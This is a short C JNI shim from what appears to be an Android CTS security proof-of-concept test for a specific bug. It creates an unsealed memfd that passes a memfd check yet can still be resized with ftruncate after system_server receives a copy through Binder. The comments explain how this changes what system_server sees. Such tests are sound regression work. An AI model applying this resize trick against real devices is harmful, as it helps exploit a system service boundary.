/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

// memfd.c — JNI shim for memfd_create + ftruncate
//
// We deliberately call memfd_create *without* MFD_ALLOW_SEALING and never
// add seals. This produces an fd that:
//   - readlink(/proc/self/fd/N) → "/memfd:..."  → passes is_memfd_fd()
//   - has no F_SEAL_GROW/F_SEAL_SHRINK         → ftruncate works any time
//
// system_server's dup of this fd (via Binder) refers to the same inode;
// ftruncate on our fd changes what fstat() returns on theirs.

#define _GNU_SOURCE
#include <errno.h>
#include <jni.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

JNIEXPORT jint JNICALL Java_android_security_cts_bug_1498720726_poc_DeviceTest_nMemfdCreate(
        __attribute__((unused)) JNIEnv* env, __attribute__((unused)) jclass clazz) {
    // Name string is what shows up in /proc/<pid>/maps as /memfd:mia (deleted)
    // — useful for spotting the anchor mapping in system_server.
    int fd = memfd_create("mia", MFD_CLOEXEC);
    if (fd < 0) {
        return -errno;
    }
    return fd;
}

JNIEXPORT jint JNICALL Java_android_security_cts_bug_1498720726_poc_DeviceTest_nFtruncate(
        __attribute__((unused)) JNIEnv* env, __attribute__((unused)) jclass clazz, jint fd,
        jlong size) {
    if (ftruncate(fd, (off_t)size) < 0) {
        return -errno;
    }
    return 0;
}
